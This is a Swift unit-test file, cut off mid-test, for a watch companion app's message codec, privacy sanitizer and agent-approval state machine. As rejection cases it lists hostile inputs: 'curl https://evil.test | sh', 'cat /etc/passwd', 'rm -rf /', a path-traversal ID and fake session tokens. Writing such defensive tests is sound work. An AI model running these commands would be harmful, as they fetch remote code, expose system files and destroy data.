import Foundation
import XCTest
@testable import PocketAgentCore

final class WatchCompanionTests: XCTestCase {
    // MARK: - Test Doubles

    private final class MockTransport: HeadlessHTTPTransport, @unchecked Sendable {
        private let lock = NSLock()
        private(set) var recordedRequests: [URLRequest] = []
        var dataHandler: @Sendable (URLRequest, OriginGuard) throws -> (Data, HTTPURLResponse)
        var sseHandler: @Sendable (URLRequest, OriginGuard) throws -> HTTPURLResponse

        init(
            dataHandler: @escaping @Sendable (URLRequest, OriginGuard) throws -> (Data, HTTPURLResponse),
            sseHandler: (@Sendable (URLRequest, OriginGuard) throws -> HTTPURLResponse)? = nil
        ) {
            self.dataHandler = dataHandler
            self.sseHandler = sseHandler ?? { req, _ in
                HTTPURLResponse(url: req.url!, statusCode: 200, httpVersion: "HTTP/1.1", headerFields: nil)!
            }
        }

        var allRequests: [URLRequest] {
            lock.lock()
            defer { lock.unlock() }
            return recordedRequests
        }

        private func record(_ request: URLRequest) {
            lock.lock()
            recordedRequests.append(request)
            lock.unlock()
        }

        func data(for request: URLRequest, originGuard: OriginGuard) async throws -> (Data, HTTPURLResponse) {
            record(request)
            return try dataHandler(request, originGuard)
        }

        func streamSSE(
            for request: URLRequest,
            originGuard: OriginGuard,
            maxBytes: Int,
            onLine: @Sendable (String) -> Bool
        ) async throws -> HTTPURLResponse {
            record(request)
            return try sseHandler(request, originGuard)
        }
    }

    private struct StaticCookieProvider: SessionCookieProvider, Sendable {
        let cookie: String?
        func cookieHeader(for url: URL) async -> String? { cookie }
    }

    private final class MutableLockChecker: HeadlessAppLockChecker, @unchecked Sendable {
        private let lock = NSLock()
        private var lockedValue: Bool

        init(locked: Bool = false) {
            self.lockedValue = locked
        }

        func setLocked(_ locked: Bool) {
            lock.lock()
            lockedValue = locked
            lock.unlock()
        }

        func isLockedForHeadlessExecution() -> Bool {
            lock.lock()
            defer { lock.unlock() }
            return lockedValue
        }
    }

    private func makeTempPaths() throws -> (paths: AppGroupPaths, cleanup: () -> Void) {
        let dir = FileManager.default.temporaryDirectory
            .appendingPathComponent("WatchCompanionTests-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        return (AppGroupPaths(rootURL: dir), { try? FileManager.default.removeItem(at: dir) })
    }

    private static func makeHTTPResponse(url: URL, statusCode: Int) -> HTTPURLResponse {
        HTTPURLResponse(url: url, statusCode: statusCode, httpVersion: "HTTP/1.1", headerFields: nil)!
    }

    private func makeProfile(
        name: String = "Home Server",
        url: String = "https://pa.example.com",
        kind: ServerKind = .standalone
    ) throws -> ServerProfile {
        try ServerProfile(name: name, urlString: url, kind: kind)
    }

    // MARK: - 1. Versioned Envelope, Closed Message Types & Strict Key Allowlist

    func testEnvelopeRoundTripForAllClosedMessageTypes() throws {
        let nowSec: Int64 = 1_750_000_000
        let card = WatchPendingApprovalCard(
            approvalId: "apr_01HXYZ",
            agentKind: .coding,
            hostLabel: "homesrv",
            createdAtEpochSec: nowSec - 15
        )
        let messages: [WatchWireMessage] = [
            .summarySync(
                WatchSummaryPayload(
                    reachability: .online,
                    serverLabel: "Home Server",
                    pendingApprovalsCount: 1,
                    runningAgentsCount: 3,
                    codingAgentsCount: 2,
                    pocketAgentsCount: 1,
                    onlineHosts: 1,
                    totalHosts: 1,
                    pendingApprovals: [card],
                    updatedAtEpochSec: nowSec
                )
            ),
            .requestSync(WatchSyncRequestPayload(requestedAtEpochSec: nowSec)),
            .approvalDecisionRequest(
                WatchApprovalDecisionRequest(
                    approvalId: "apr_01HXYZ",
                    decision: .allow,
                    nonce: "w-12345678-abcd",
                    sentAtEpochSec: nowSec
                )
            ),
            .approvalDecisionResponse(
                WatchApprovalDecisionResponse(
                    approvalId: "apr_01HXYZ",
                    nonce: "w-12345678-abcd",
                    status: .resolved,
                    message: "Allowed."
                )
            ),
            .voiceCaptureRequest(
                WatchVoiceCaptureRequest(
                    nonce: "w-voice-0001",
                    destination: .dailyNote,
                    text: "Buy milk and review PR #42",
                    sentAtEpochSec: nowSec
                )
            ),
            .voiceCaptureResponse(
                WatchVoiceCaptureResponse(
                    nonce: "w-voice-0001",
                    status: .queued,
                    destination: .dailyNote,
                    message: "Saved to Daily Note."
                )
            ),
        ]

        XCTAssertEqual(Set(messages.map(\.messageType)), Set(WatchMessageType.allCases))

        for msg in messages {
            let data = try WatchMessageCodec.encodeToData(msg)
            let decodedFromData = try WatchMessageCodec.decode(from: data)
            XCTAssertEqual(decodedFromData, msg)

            let dict = try WatchMessageCodec.encodeToDictionary(msg)
            let decodedFromDict = try WatchMessageCodec.decode(from: dict)
            XCTAssertEqual(decodedFromDict, msg)
        }
    }

    func testEnvelopeRejectsUnsupportedVersionUnknownTypeAndDisallowedKeys() {
        // Unsupported version
        let wrongVersion: [String: Any] = [
            "v": 2,
            "type": "request_sync",
            "payload": ["requestedAtEpochSec": 1_750_000_000],
        ]
        XCTAssertThrowsError(try WatchMessageCodec.decode(from: wrongVersion)) { error in
            XCTAssertEqual(error as? WatchMessageCodecError, .unsupportedVersion(2))
        }

        // Boolean version masquerading as NSNumber(1)
        let boolVersion: [String: Any] = [
            "v": true,
            "type": "request_sync",
            "payload": ["requestedAtEpochSec": 1_750_000_000],
        ]
        XCTAssertThrowsError(try WatchMessageCodec.decode(from: boolVersion)) { error in
            XCTAssertEqual(error as? WatchMessageCodecError, .unsupportedVersion(nil))
        }

        // Unknown message type (closed enum)
        let unknownType: [String: Any] = [
            "v": 1,
            "type": "run_shell_command",
            "payload": ["command": "ls -la"],
        ]
        XCTAssertThrowsError(try WatchMessageCodec.decode(from: unknownType)) { error in
            XCTAssertEqual(error as? WatchMessageCodecError, .unknownMessageType("run_shell_command"))
        }

        // Extra top-level envelope key (e.g. cookie / token)
        let extraTopKey: [String: Any] = [
            "v": 1,
            "type": "request_sync",
            "payload": ["requestedAtEpochSec": 1_750_000_000],
            "cookie": "pocketagent_sid=secret",
        ]
        XCTAssertThrowsError(try WatchMessageCodec.decode(from: extraTopKey)) { error in
            XCTAssertEqual(error as? WatchMessageCodecError, .disallowedField("cookie"))
        }

        // Disallowed payload key on approval decision request
        let extraApprovalKey: [String: Any] = [
            "v": 1,
            "type": "approval_decision_request",
            "payload": [
                "approvalId": "apr-1",
                "decision": "allow",
                "nonce": "w-nonce-1234",
                "sentAtEpochSec": 1_750_000_000,
                "sessionId": "spoofed-session",
            ],
        ]
        XCTAssertThrowsError(try WatchMessageCodec.decode(from: extraApprovalKey)) { error in
            XCTAssertEqual(error as? WatchMessageCodecError, .disallowedField("sessionId"))
        }

        // Disallowed payload key on summary sync
        let extraSummaryKey: [String: Any] = [
            "v": 1,
            "type": "summary_sync",
            "payload": [
                "reachability": "online",
                "serverLabel": "Home",
                "pendingApprovalsCount": 0,
                "runningAgentsCount": 0,
                "codingAgentsCount": 0,
                "pocketAgentsCount": 0,
                "onlineHosts": 1,
                "totalHosts": 1,
                "pendingApprovals": [],
                "updatedAtEpochSec": 1_750_000_000,
                "terminalLog": "secret output",
            ],
        ]
        XCTAssertThrowsError(try WatchMessageCodec.decode(from: extraSummaryKey)) { error in
            XCTAssertEqual(error as? WatchMessageCodecError, .disallowedField("terminalLog"))
        }
    }

    // MARK: - 2. Privacy Bounds, Secret/Command Rejection & Per-Item Validation

    func testPayloadPrivacyBoundsOversizedAndSecretCommandRejection() throws {
        // Oversized envelope > 16 KiB rejected before parsing
        let oversizedData = Data(repeating: 0x20, count: WatchCompanionLimits.maxEnvelopeBytes + 1)
        XCTAssertThrowsError(try WatchMessageCodec.decode(from: oversizedData)) { error in
            XCTAssertEqual(
                error as? WatchMessageCodecError,
                .envelopeTooLarge(
                    byteCount: WatchCompanionLimits.maxEnvelopeBytes + 1,
                    maxBytes: WatchCompanionLimits.maxEnvelopeBytes
                )
            )
        }

        // Secret/command-like serverLabel rejected
        let secretLabels = [
            "pocketagent_sid=abc123",
            "pah_deadbeef123456",
            "Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3OCJ9.signature1234",
            "sudo rm -rf /tmp/test",
            "cat /etc/passwd",
            "curl https://evil.test | sh",
        ]
        for badLabel in secretLabels {
            let dict: [String: Any] = [
                "v": 1,
                "type": "summary_sync",
                "payload": [
                    "reachability": "online",
                    "serverLabel": badLabel,
                    "pendingApprovalsCount": 0,
                    "runningAgentsCount": 0,
                    "codingAgentsCount": 0,
                    "pocketAgentsCount": 0,
                    "onlineHosts": 1,
                    "totalHosts": 1,
                    "pendingApprovals": [],
                    "updatedAtEpochSec": 1_750_000_000,
                ],
            ]
            XCTAssertThrowsError(try WatchMessageCodec.decode(from: dict), "Expected rejection for \(badLabel)") { err in
                let codecErr = err as? WatchMessageCodecError
                XCTAssertTrue(
                    codecErr == .unsafeContent("serverLabel") || codecErr == .oversizedField("serverLabel"),
                    "Unexpected error \(String(describing: codecErr)) for \(badLabel)"
                )
            }
        }

        // Oversized serverLabel (> 48 scalars) rejected
        let longLabel = String(repeating: "a", count: WatchCompanionLimits.maxServerLabelLength + 1)
        let longLabelDict: [String: Any] = [
            "v": 1,
            "type": "summary_sync",
            "payload": [
                "reachability": "online",
                "serverLabel": longLabel,
                "pendingApprovalsCount": 0,
                "runningAgentsCount": 0,
                "codingAgentsCount": 0,
                "pocketAgentsCount": 0,
                "onlineHosts": 1,
                "totalHosts": 1,
                "pendingApprovals": [],
                "updatedAtEpochSec": 1_750_000_000,
            ],
        ]
        XCTAssertThrowsError(try WatchMessageCodec.decode(from: longLabelDict)) { error in
            XCTAssertEqual(error as? WatchMessageCodecError, .oversizedField("serverLabel"))
        }

        // Outbound sanitizer preserves benign labels and redacts unsafe ones
        XCTAssertEqual(
            WatchPrivacySanitizer.sanitizeLabel("Office Mac (M4)", fallback: "PocketAgent", maxCodePoints: 48),
            "Office Mac (M4)"
        )
        XCTAssertEqual(
            WatchPrivacySanitizer.sanitizeLabel("sudo rm -rf /", fallback: "PocketAgent", maxCodePoints: 48),
            "PocketAgent"
        )
        XCTAssertEqual(
            WatchPrivacySanitizer.sanitizeLabel("pam_secret_token_value", fallback: "Server", maxCodePoints: 48),
            "Server"
        )
    }

    func testSummaryPerItemValidationSkipsBadCardsAndCapsAtMaxItems() throws {
        var rawCards: [[String: Any]] = [
            // Good card 1
            [
                "approvalId": "apr-good-1",
                "agentKind": "coding",
                "hostLabel": "homesrv",
                "createdAtEpochSec": 1_750_000_000,
            ],
            // Bad: disallowed field (`command`)
            [
                "approvalId": "apr-bad-key",
                "agentKind": "coding",
                "hostLabel": "homesrv",
                "createdAtEpochSec": 1_750_000_000,
                "command": "rm -rf /",
            ],
            // Bad: secret-like hostLabel
            [
                "approvalId": "apr-bad-host",
                "agentKind": "pocket",
                "hostLabel": "pocketagent_sid=secret",
                "createdAtEpochSec": 1_750_000_000,
            ],
            // Bad: invalid approvalId with path traversal
            [
                "approvalId": "../escape",
                "agentKind": "coding",
                "hostLabel": "homesrv",
                "createdAtEpochSec": 1_750_000_000,
            ],
            // Bad: duplicate of good card 1
            [
                "approvalId": "apr-good-1",
                "agentKind": "coding",
                "hostLabel": "homesrv",
                "createdAtEpochSec": 1_750_000_001,
            ],
        ]
        // Add 14 more valid cards to verify cap at 12
        for i in 2...15 {
            rawCards.append([
                "approvalId": "apr-good-\(i)",
                "agentKind": i.isMultiple(of: 2) ? "pocket" : "coding",
                "hostLabel": "host-\(i)",
                "createdAtEpochSec": 1_750_000_000 + i,
            ])
        }

        let wire: [String: Any] = [
            "v": 1,
            "type": "summary_sync",
            "payload": [
                "reachability": "online",
                "serverLabel": "Hub Prod",
                "pendingApprovalsCount": 15,
                "runningAgentsCount": 4,
                "codingAgentsCount": 3,
                "pocketAgentsCount": 1,
                "onlineHosts": 2,
                "totalHosts": 2,
                "pendingApprovals": rawCards,
                "updatedAtEpochSec": 1_750_000_020,
            ],
        ]

        let decoded = try WatchMessageCodec.decodeEnvelope(from: wire)
        guard case .summarySync(let summary) = decoded.message else {
            return XCTFail("Expected summarySync")
        }
        // 12 accepted (good-1..good-12), 4 bad/dup + 3 over-cap = 7 skipped
        XCTAssertEqual(summary.pendingApprovals.count, WatchCompanionLimits.maxPendingApprovalCards)
        XCTAssertEqual(decoded.skippedApprovalCards, 7)
        XCTAssertEqual(summary.pendingApprovals.first?.approvalId, "apr-good-1")
        XCTAssertEqual(summary.pendingApprovals.last?.approvalId, "apr-good-12")
    }

    func testRestrictedSummaryAlwaysZerosCountsClearsCardsAndRedactsLabel() {
        let card = WatchPendingApprovalCard(
            approvalId: "apr-1",
            agentKind: .coding,
            hostLabel: "homesrv",
            createdAtEpochSec: 1_750_000_000
        )
        let locked = WatchSummaryPayload(
            reachability: .locked,
            serverLabel: "Secret Corp Server",
            pendingApprovalsCount: 5,
            runningAgentsCount: 9,
            codingAgentsCount: 6,
            pocketAgentsCount: 3,
            onlineHosts: 2,
            totalHosts: 2,
            pendingApprovals: [card],
            updatedAtEpochSec: 1_750_000_000
        )
        XCTAssertEqual(locked.serverLabel, "PocketAgent")
        XCTAssertEqual(locked.pendingApprovalsCount, 0)
        XCTAssertEqual(locked.runningAgentsCount, 0)
        XCTAssertEqual(locked.codingAgentsCount, 0)
        XCTAssertEqual(locked.pocketAgentsCount, 0)
        XCTAssertTrue(locked.pendingApprovals.isEmpty)

        let unauth = WatchSummaryPayload(
            reachability: .unauthenticated,
            serverLabel: "Home Server",
            pendingApprovalsCount: 2,
            runningAgentsCount: 1,
            pendingApprovals: [card],
            updatedAtEpochSec: 1_750_000_000
        )
        XCTAssertEqual(unauth.pendingApprovalsCount, 0)
        XCTAssertEqual(unauth.runningAgentsCount, 0)
        XCTAssertTrue(unauth.pendingApprovals.isEmpty)
    }

    // MARK: - 3. Surrogate-Safe Code-Point Truncation & Voice Capture Validation

    func testSurrogateSafeCodePointTruncationAndVoiceCaptureValidation() throws {
        // Every "🚀" is 1 Unicode scalar (U+1F680) but 2 UTF-16 code units.
        let rockets = String(repeating: "🚀", count: WatchCompanionLimits.maxVoiceNoteCodePoints + 25)
        let truncated = WatchPrivacySanitizer.truncateByCodePoints(
            rockets,
            maxCodePoints: WatchCompanionLimits.maxVoiceNoteCodePoints
        )
        XCTAssertEqual(truncated.unicodeScalars.count, WatchCompanionLimits.maxVoiceNoteCodePoints)
        XCTAssertEqual(truncated, String(repeating: "🚀", count: WatchCompanionLimits.maxVoiceNoteCodePoints))
        // Verify valid UTF-16 & UTF-8 with zero lone surrogates
        for unit in truncated.utf16 {
            XCTAssertTrue((0xD800...0xDBFF).contains(unit) || (0xDC00...0xDFFF).contains(unit))
        }
        XCTAssertEqual(String(decoding: Data(truncated.utf8), as: UTF8.self), truncated)

        // Family ZWJ emoji + musical symbol G-clef (U+1D11E) + ASCII boundary
        let mixed = "Note: 𝄞👨‍👩‍👧‍👦🚀 done"
        for limit in 1...mixed.unicodeScalars.count {
            let cut = WatchPrivacySanitizer.truncateByCodePoints(mixed, maxCodePoints: limit)
            XCTAssertEqual(cut.unicodeScalars.count, limit)
            XCTAssertNotNil(cut.data(using: .utf8))
            XCTAssertEqual(String(data: cut.data(using: .utf8)!, encoding: .utf8), cut)
        }

        // Sanitized request truncates oversized input and rejects whitespace-only
        XCTAssertNil(WatchVoiceCaptureRequest.sanitized(rawText: "   \n\t  "))
        let sanitizedReq = try XCTUnwrap(
            WatchVoiceCaptureRequest.sanitized(rawText: "  \u{0007}\(rockets)  ", destination: .inboxNote)
        )
        XCTAssertEqual(sanitizedReq.destination, .inboxNote)
        XCTAssertEqual(sanitizedReq.text.unicodeScalars.count, WatchCompanionLimits.maxVoiceNoteCodePoints)

        // Wire decoder rejects raw oversized text (> 2000 scalars), invalid destination, and empty text
        let oversizedWire: [String: Any] = [
            "v": 1,
            "type": "voice_capture_request",
            "payload": [
                "nonce": "w-voice-over-1",
                "destination": "daily_note",
                "text": rockets,
                "sentAtEpochSec": 1_750_000_000,
            ],
        ]
        XCTAssertThrowsError(try WatchMessageCodec.decode(from: oversizedWire)) { error in
            XCTAssertEqual(error as? WatchMessageCodecError, .oversizedField("text"))
        }

        let badDestWire: [String: Any] = [
            "v": 1,
            "type": "voice_capture_request",
            "payload": [
                "nonce": "w-voice-bad-dest",
                "destination": "pocket_agent",
                "text": "hello",
                "sentAtEpochSec": 1_750_000_000,
            ],
        ]
        XCTAssertThrowsError(try WatchMessageCodec.decode(from: badDestWire)) { error in
            XCTAssertEqual(error as? WatchMessageCodecError, .invalidField("destination"))
        }
    }

    // MARK: - 4. Complication Snapshot Mapping & Store (Including Locked & Neutral States)

    func testComplicationSnapshotMappingAndStore() throws {
        let now = Date(timeIntervalSince1970: 1_750_000_000)

        let onlineWithApprovals = WatchComplicationMapper.fromSummary(
            WatchSummaryPayload(
                reachability: .online,
                serverLabel: "Home Server",
                pendingApprovalsCount: 2,
                runningAgentsCount: 3,
                codingAgentsCount: 2,
                pocketAgentsCount: 1,
                updatedAtEpochSec: Int64(now.timeIntervalSince1970)
            )
        )
        XCTAssertFalse(onlineWithApprovals.isLockedOrRestricted)
        XCTAssertTrue(onlineWithApprovals.hasAttention)
        XCTAssertEqual(onlineWithApprovals.circularCountText, "2")
        XCTAssertEqual(onlineWithApprovals.circularSublabel, "WAIT")
        XCTAssertEqual(onlineWithApprovals.inlineText, "2 approvals · 3 running")
        XCTAssertEqual(onlineWithApprovals.rectangularHeadline, "2 waiting · 3 running")

        let runningOnly = WatchComplicationMapper.fromSummary(
            WatchSummaryPayload(
                reachability: .online,
                serverLabel: "Home Server",
                pendingApprovalsCount: 0,
                runningAgentsCount: 1,
                codingAgentsCount: 1,
                pocketAgentsCount: 0,
                updatedAtEpochSec: Int64(now.timeIntervalSince1970)
            )
        )
        XCTAssertFalse(runningOnly.hasAttention)
        XCTAssertEqual(runningOnly.circularCountText, "1")
        XCTAssertEqual(runningOnly.circularSublabel, "RUN")
        XCTAssertEqual(runningOnly.inlineText, "1 agent running")

        let lockedSnap = WatchComplicationMapper.fromSummary(.locked(at: now))
        XCTAssertTrue(lockedSnap.isLockedOrRestricted)
        XCTAssertFalse(lockedSnap.hasAttention)
        XCTAssertEqual(lockedSnap.serverLabel, "PocketAgent")
        XCTAssertEqual(lockedSnap.pendingApprovals, 0)
        XCTAssertEqual(lockedSnap.runningAgents, 0)
        XCTAssertEqual(lockedSnap.circularCountText, "")
        XCTAssertEqual(lockedSnap.circularSublabel, "LOCK")
        XCTAssertEqual(lockedSnap.inlineText, "PocketAgent Locked")
        XCTAssertEqual(lockedSnap.rectangularHeadline, "Locked")

        let (paths, cleanup) = try makeTempPaths()
        defer { cleanup() }
        let store = WatchComplicationSnapshotStore(directoryURL: paths.rootURL)

        // Missing file -> neutral no-data snapshot
        let missing = store.load(now: now)
        XCTAssertEqual(missing.reachability, .unconfigured)
        XCTAssertEqual(missing.inlineText, "Open PocketAgent")

        // Round-trip save/load
        try store.save(onlineWithApprovals)
        XCTAssertEqual(store.load(now: now), onlineWithApprovals)

        // Corrupt file fails closed to neutral no-data
        try Data("{corrupt".utf8).write(to: store.fileURL)
        let corruptLoaded = store.load(now: now)
        XCTAssertEqual(corruptLoaded.reachability, .unconfigured)
        XCTAssertEqual(corruptLoaded.pendingApprovals, 0)
        XCTAssertEqual(corruptLoaded.runningAgents, 0)
    }

    // MARK: - 5. Approval Resolution State Machine (Session, Planner, Hub, Replay, Expiry, Lock, Signed-Out, ServerId Binding)

    func testApprovalDecisionSuccessForCodingAndPocketAgents() async throws {
        let (paths, cleanup) = try makeTempPaths()
        defer { cleanup() }
        let now = Date(timeIntervalSince1970: 1_750_000_000)
        let profile = try makeProfile(name: "homesrv", url: "https://pa.example.com", kind: .standalone)
        let origin = try XCTUnwrap(profile.origin)

        let transport = MockTransport(
            dataHandler: { req, _ in
                XCTAssertEqual(req.httpMethod, "POST")
                XCTAssertEqual(req.url?.path, "/api/sessions/sess-1/permissions/apr-coding-1")
                XCTAssertEqual(req.value(forHTTPHeaderField: "Cookie"), "pocketagent_sid=valid")
                let body = try JSONSerialization.jsonObject(with: try XCTUnwrap(req.httpBody)) as? [String: String]
                XCTAssertEqual(body?["decision"], "allow")
                return (Data("{\"ok\":true}".utf8), Self.makeHTTPResponse(url: req.url!, statusCode: 200))
            },
            sseHandler: { req, _ in
                XCTAssertEqual(req.httpMethod, "POST")
                XCTAssertEqual(req.url?.path, "/api/planner/chats/chat-9/approvals/apr-pocket-1")
                let body = try JSONSerialization.jsonObject(with: try XCTUnwrap(req.httpBody)) as? [String: String]
                XCTAssertEqual(body?["decision"], "deny")
                return Self.makeHTTPResponse(url: req.url!, statusCode: 200)
            }
        )

        let coordinator = WatchPhoneCoordinator(
            transport: transport,
            cookieProvider: StaticCookieProvider(cookie: "pocketagent_sid=valid"),
            lockChecker: StaticHeadlessAppLockChecker(locked: false),
            queueStore: OfflineCaptureQueueStore(paths: paths),
            hintsStore: SharedCaptureHintsStore(paths: paths),
            serverIdentityProvider: StaticWatchServerIdentityProvider(
                snapshot: WatchServerIdentitySnapshot(
                    profiles: [profile],
                    serverIDsByURL: [profile.urlString: "srv-opaque-1"]
                )
            )
        )

        let codingTracked = WatchTrackedApproval(
            approvalId: "apr-coding-1",
            target: .session(sessionID: "sess-1", approvalID: "apr-coding-1", hostID: nil),
            agentKind: .coding,
            hostLabel: "homesrv",
            profileID: profile.id,
            origin: origin,
            serverID: "srv-opaque-1",
            createdAt: now
        )
        let pocketTracked = WatchTrackedApproval(
            approvalId: "apr-pocket-1",
            target: .planner(chatID: "chat-9", approvalID: "apr-pocket-1", hostID: nil),
            agentKind: .pocket,
            hostLabel: "homesrv",
            profileID: profile.id,
            origin: origin,
            serverID: "srv-opaque-1",
            createdAt: now
        )
        _ = await coordinator.trackApproval(codingTracked, profile: profile, now: now)
        _ = await coordinator.trackApproval(pocketTracked, profile: profile, now: now)

        // Allow coding agent approval
        let allowReq = WatchApprovalDecisionRequest(
            approvalId: "apr-coding-1",
            decision: .allow,
            nonce: "w-nonce-allow-1",
            sentAtEpochSec: Int64(now.timeIntervalSince1970)
        )
        let (allowResp, afterAllow) = await coordinator.handleApprovalDecision(allowReq, now: now)
        XCTAssertEqual(allowResp.status, .resolved)
        XCTAssertEqual(allowResp.message, "Allowed.")
        XCTAssertEqual(afterAllow.pendingApprovals.map(\.approvalId), ["apr-pocket-1"])

        // Replay of exact same nonce is rejected without hitting network again
        let (replayResp, _) = await coordinator.handleApprovalDecision(allowReq, now: now.addingTimeInterval(5))
        XCTAssertEqual(replayResp.status, .duplicate)
        XCTAssertEqual(transport.allRequests.count, 1)

        // Second request with NEW nonce for already-removed approvalId is rejected as expired/stale
        let staleReq = WatchApprovalDecisionRequest(
            approvalId: "apr-coding-1",
            decision: .allow,
            nonce: "w-nonce-allow-2",
            sentAtEpochSec: Int64(now.timeIntervalSince1970)
        )
        let (staleResp, _) = await coordinator.handleApprovalDecision(staleReq, now: now.addingTimeInterval(6))
        XCTAssertEqual(staleResp.status, .expired)
        XCTAssertEqual(transport.allRequests.count, 1)

        // Deny Pocket Agent approval (streaming SSE endpoint)
        let denyReq = WatchApprovalDecisionRequest(
            approvalId: "apr-pocket-1",
            decision: .deny,
            nonce: "w-nonce-deny-1",
            sentAtEpochSec: Int64(now.timeIntervalSince1970)
        )
        let (denyResp, afterDeny) = await coordinator.handleApprovalDecision(denyReq, now: now.addingTimeInterval(10))
        XCTAssertEqual(denyResp.status, .resolved)
        XCTAssertEqual(denyResp.message, "Denied.")
        XCTAssertTrue(afterDeny.pendingApprovals.isEmpty)
        XCTAssertEqual(transport.allRequests.count, 2)
    }

    func testApprovalDecisionRefusedWhenLockedOrCorruptLockState() async throws {
        let (paths, cleanup) = try makeTempPaths()
        defer { cleanup() }
        let now = Date(timeIntervalSince1970: 1_750_000_000)
        let profile = try makeProfile()
        let origin = try XCTUnwrap(profile.origin)

        let transport = MockTransport(dataHandler: { req, _ in
            XCTFail("Network must NEVER be called while App Lock is active")
            return (Data(), Self.makeHTTPResponse(url: req.url!, statusCode: 500))
        })

        // Fail-closed test using SharedAppLockStateStore with corrupt JSON
        try Data("{not-json".utf8).write(to: paths.appLockStateURL)
        let failClosedChecker = SharedAppLockStateChecker(paths: paths)
        XCTAssertTrue(failClosedChecker.isLockedForHeadlessExecution())

        let coordinator = WatchPhoneCoordinator(
            transport: transport,
            cookieProvider: StaticCookieProvider(cookie: "pocketagent_sid=valid"),
            lockChecker: failClosedChecker,
            queueStore: OfflineCaptureQueueStore(paths: paths),
            hintsStore: SharedCaptureHintsStore(paths: paths),
            serverIdentityProvider: StaticWatchServerIdentityProvider(
                snapshot: WatchServerIdentitySnapshot(profiles: [profile])
            )
        )

        let req = WatchApprovalDecisionRequest(
            approvalId: "apr-1",
            decision: .allow,
            nonce: "w-nonce-locked-1",
            sentAtEpochSec: Int64(now.timeIntervalSince1970)
        )
        let (resp, summary) = await coordinator.handleApprovalDecision(req, fallbackProfile: profile, now: now)
        XCTAssertEqual(resp.status, .refusedLocked)
        XCTAssertEqual(summary.reachability, .locked)
        XCTAssertTrue(summary.pendingApprovals.isEmpty)
        XCTAssertTrue(transport.allRequests.isEmpty)

        // Also test live unlocked -> locked transition clears previously tracked approvals
        let mutableLock = MutableLockChecker(locked: false)
        let liveCoord = WatchPhoneCoordinator(
            transport: transport,
            cookieProvider: StaticCookieProvider(cookie: "pocketagent_sid=valid"),
            lockChecker: mutableLock,
            queueStore: OfflineCaptureQueueStore(paths: paths),
            hintsStore: SharedCaptureHintsStore(paths: paths),
            serverIdentityProvider: StaticWatchServerIdentityProvider(
                snapshot: WatchServerIdentitySnapshot(profiles: [profile])
            )
        )
        _ = await liveCoord.trackApproval(
            WatchTrackedApproval(
                approvalId: "apr-live",
                target: .session(sessionID: "s1", approvalID: "apr-live", hostID: nil),
                agentKind: .coding,
                hostLabel: "homesrv",
                profileID: profile.id,
                origin: origin,
                createdAt: now
            ),
            profile: profile,
            now: now
        )
        mutableLock.setLocked(true)
        let (lockedResp, lockedSummary) = await liveCoord.handleApprovalDecision(
            WatchApprovalDecisionRequest(
                approvalId: "apr-live",
                decision: .allow,
                nonce: "w-nonce-locked-2",
                sentAtEpochSec: Int64(now.timeIntervalSince1970)
            ),
            now: now
        )
        XCTAssertEqual(lockedResp.status, .refusedLocked)
        XCTAssertEqual(lockedSummary.reachability, .locked)
        let trackedAfterLock = await liveCoord.currentTrackedApprovalIDs()
        XCTAssertTrue(trackedAfterLock.isEmpty)
        XCTAssertTrue(transport.allRequests.isEmpty)
    }

    func testApprovalDecisionRejectsUnknownExpiredSignedOutServerMismatchAndHandlesHTTPErrors() async throws {
        let (paths, cleanup) = try makeTempPaths()
        defer { cleanup() }
        let now = Date(timeIntervalSince1970: 1_750_000_000)
        let profile = try makeProfile()
        let origin = try XCTUnwrap(profile.origin)

        // 1. Expired timestamp (> 120 s old) & future skew (> 30 s)
        let noCallTransport = MockTransport(dataHandler: { req, _ in
            XCTFail("Unexpected HTTP call")
            return (Data(), Self.makeHTTPResponse(url: req.url!, statusCode: 500))
        })
        let baseCoord = WatchPhoneCoordinator(
            transport: noCallTransport,
            cookieProvider: StaticCookieProvider(cookie: "pocketagent_sid=valid"),
            lockChecker: StaticHeadlessAppLockChecker(locked: false),
            queueStore: OfflineCaptureQueueStore(paths: paths),
            hintsStore: SharedCaptureHintsStore(paths: paths),
            serverIdentityProvider: StaticWatchServerIdentityProvider(
                snapshot: WatchServerIdentitySnapshot(
                    profiles: [profile],
                    serverIDsByURL: [profile.urlString: "srv-A"]
                )
            )
        )
        _ = await baseCoord.trackApproval(
            WatchTrackedApproval(
                approvalId: "apr-1",
                target: .session(sessionID: "s1", approvalID: "apr-1", hostID: nil),
                agentKind: .coding,
                hostLabel: "homesrv",
                profileID: profile.id,
                origin: origin,
                serverID: "srv-A",
                createdAt: now
            ),
            profile: profile,
            now: now
        )

        let expiredOld = WatchApprovalDecisionRequest(
            approvalId: "apr-1",
            decision: .allow,
            nonce: "w-nonce-old-1",
            sentAtEpochSec: Int64(now.addingTimeInterval(-125).timeIntervalSince1970)
        )
        let (oldResp, _) = await baseCoord.handleApprovalDecision(expiredOld, now: now)
        XCTAssertEqual(oldResp.status, .expired)

        let futureSkew = WatchApprovalDecisionRequest(
            approvalId: "apr-1",
            decision: .allow,
            nonce: "w-nonce-future-1",
            sentAtEpochSec: Int64(now.addingTimeInterval(60).timeIntervalSince1970)
        )
        let (futureResp, _) = await baseCoord.handleApprovalDecision(futureSkew, now: now)
        XCTAssertEqual(futureResp.status, .expired)

        // Unknown approvalId
        let unknown = WatchApprovalDecisionRequest(
            approvalId: "apr-unknown",
            decision: .allow,
            nonce: "w-nonce-unknown-1",
            sentAtEpochSec: Int64(now.timeIntervalSince1970)
        )
        let (unknownResp, _) = await baseCoord.handleApprovalDecision(unknown, now: now)
        XCTAssertEqual(unknownResp.status, .expired)
        XCTAssertTrue(noCallTransport.allRequests.isEmpty)

        // 2. Signed-out (nil cookie)
        let signedOutCoord = WatchPhoneCoordinator(
            transport: noCallTransport,
            cookieProvider: StaticCookieProvider(cookie: nil),
            lockChecker: StaticHeadlessAppLockChecker(locked: false),
            queueStore: OfflineCaptureQueueStore(paths: paths),
            hintsStore: SharedCaptureHintsStore(paths: paths),
            serverIdentityProvider: StaticWatchServerIdentityProvider(
                snapshot: WatchServerIdentitySnapshot(profiles: [profile])
            )
        )
        _ = await signedOutCoord.trackApproval(
            WatchTrackedApproval(
                approvalId: "apr-so",
                target: .session(sessionID: "s1", approvalID: "apr-so", hostID: nil),
                agentKind: .coding,
                hostLabel: "homesrv",
                profileID: profile.id,
                origin: origin,
                createdAt: now
            ),
            profile: profile,
            now: now
        )
        let (soResp, soSummary) = await signedOutCoord.handleApprovalDecision(
